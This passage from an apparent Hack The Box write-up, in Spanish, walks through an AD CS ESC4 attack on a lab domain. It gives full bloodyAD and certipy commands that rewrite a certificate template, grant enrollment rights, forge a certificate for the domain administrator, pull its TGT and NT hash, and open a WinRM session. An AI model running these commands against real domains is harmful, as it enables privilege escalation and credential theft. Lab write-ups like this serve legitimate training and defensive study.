Ahora quiero saber qué puede hacer esta cuenta en `ping.htb`. Para que `bloodyAD` no se me líe con el cambio de realm le dejo preparado el ticket de `ldap/DC1.ping.htb` con [kvno](https://web.mit.edu/kerberos/krb5-latest/doc/user/user_commands/kvno.html), la utilidad de MIT Kerberos que pide el ticket de un servicio y lo guarda en el ccache (usa la librería del sistema, que ya conoce los dos realms). Después repito el `get writable`, ahora sobre `ping.htb` y como `r.martinelli`.

```bash
KRB5CCNAME=r.martinelli.ccache proxychains -q kvno ldap/DC1.ping.htb@PING.HTB

KRB5CCNAME=r.martinelli.ccache proxychains -q bloodyAD --host DC1.ping.htb -d ping.htb -k get writable
```

![](image-20261129-100850.png)

`kvno` responde con `kvno = 7`, o sea que el ticket está emitido. En el `get writable`, además de lo habitual y de su propio objeto en `ForeignSecurityPrincipals`, sale que `r.martinelli` puede escribir sobre la **plantilla de certificado** `SmartcardAuthentication`: sus atributos, su propietario y su DACL. Supongo que le viene de estar en `CA Managers`, que al final hacía honor al nombre.

### Explotación de ESC4

Poder escribir en una plantilla de certificado sin ser administrador es lo que se conoce como **ESC4**, y permite reescribirla hasta dejarla como una **ESC1**, que es la que deja pedir un certificado a nombre de cualquier cuenta del dominio.

La teoría de ESC4 (los permisos sobre la plantilla y lo que hay que cambiarle) la tengo explicada en [su entrada del blog](https://ciberguenzas.github.io/posts/adcs-esc4/).

Antes de meterle mano a `SmartcardAuthentication` quiero ver cómo está. Uso otra vez `certipy-ad find`, sin `-vulnerable` y con el ticket de `c.roberts`, que para leer plantillas sobra, y recorto la salida con un `grep -A 45`.

```bash
KRB5CCNAME=c.roberts.ccache certipy-ad find -stdout -k -target dc1.ping.htb -dc-host dc1.ping.htb -dc-ip 10.129.93.192 | grep -A 45 'Template Name.*SmartcardAuthentication'
```

![](image-20261129-102314.png)

Está publicada y habilitada, vale para autenticarse (`Client Authentication: True`) y se emite sin aprobación ni firmas. Para dejarla como una ESC1 le faltan dos cosas: que quien pide el certificado pueda elegir a nombre de quién va (ahora `Enrollee Supplies Subject` está en `False` y la CA lo monta a partir de la cuenta que hace la solicitud) y que yo pueda inscribirme, porque el derecho de inscripción solo lo tienen `Domain Admins` y `Enterprise Admins`.

Lo primero se arregla escribiendo un `1` en `msPKI-Certificate-Name-Flag` con `bloodyAD set object`, autenticado como `r.martinelli`. Ese valor pisa los indicadores que había y deja solo `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, el que permite al solicitante elegir el titular.

```bash
KRB5CCNAME=r.martinelli.ccache proxychains -q bloodyAD --host DC1.ping.htb -d ping.htb -k set object 'CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb' msPKI-Certificate-Name-Flag -v 1
```

![](image-20261129-102410.png)

Para lo segundo doy control total sobre la plantilla con `add genericAll`, que incluye el derecho de inscripción. Se lo doy a mi viejo amigo `c.roberts`, por su SID, para pedir el certificado con la cuenta de `ping.htb` que ya venía usando contra esta CA.

```bash
KRB5CCNAME=r.martinelli.ccache proxychains -q bloodyAD --host DC1.ping.htb -d ping.htb -k add genericAll 'CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb' 'S-1-5-21-750635624-2058721901-1932338391-2617'
```

![](image-20261129-102437.png)

Con la plantilla ya tuneada repito el `certipy-ad req` de ESC13 cambiando la plantilla y añadiendo dos opciones, `-upn` con el titular que quiero, `administrator@ping.htb`, y `-sid` con su SID, el del dominio acabado en `500`. El SID hace falta desde el parche [KB5014754](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16) de mayo de 2022, porque desde entonces la CA mete en los certificados la extensión `1.3.6.1.4.1.311.25.2` con el SID de la cuenta y el DC rechaza la autenticación si no coincide con el de quien se autentica.

```bash
KRB5CCNAME=c.roberts.ccache certipy-ad req -k -target dc1.ping.htb -target-ip 10.129.93.192 -dc-host dc1.ping.htb -dc-ip 10.129.93.192 -ca ping-DC1-CA -template SmartcardAuthentication -upn administrator@ping.htb -sid 'S-1-5-21-750635624-2058721901-1932338391-500'
```

![](image-20261129-102538.png)

La CA me emite tan campante un certificado con el UPN `administrator@ping.htb` y el SID de `Administrator`, que `certipy` guarda en `administrator.pfx`. Con él me autentico por PKINIT igual que en ESC13.

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.93.192
```

![](image-20261129-102615.png)

`certipy` saca el TGT de `administrator@ping.htb` a `administrator.ccache`, y de paso su hash NT. Con ese ticket abro la sesión de WinRM en DC1, esta vez sin `proxychains` porque al KDC de `PING.HTB` llego directamente.

```bash
KRB5CCNAME=administrator.ccache evil-winrm-py -i dc1.ping.htb -k
```

![](image-20261129-102643.png)

Y ahí está la sesión como `ping\administrator` en DC1, que después de dos semanas ya tocaba.
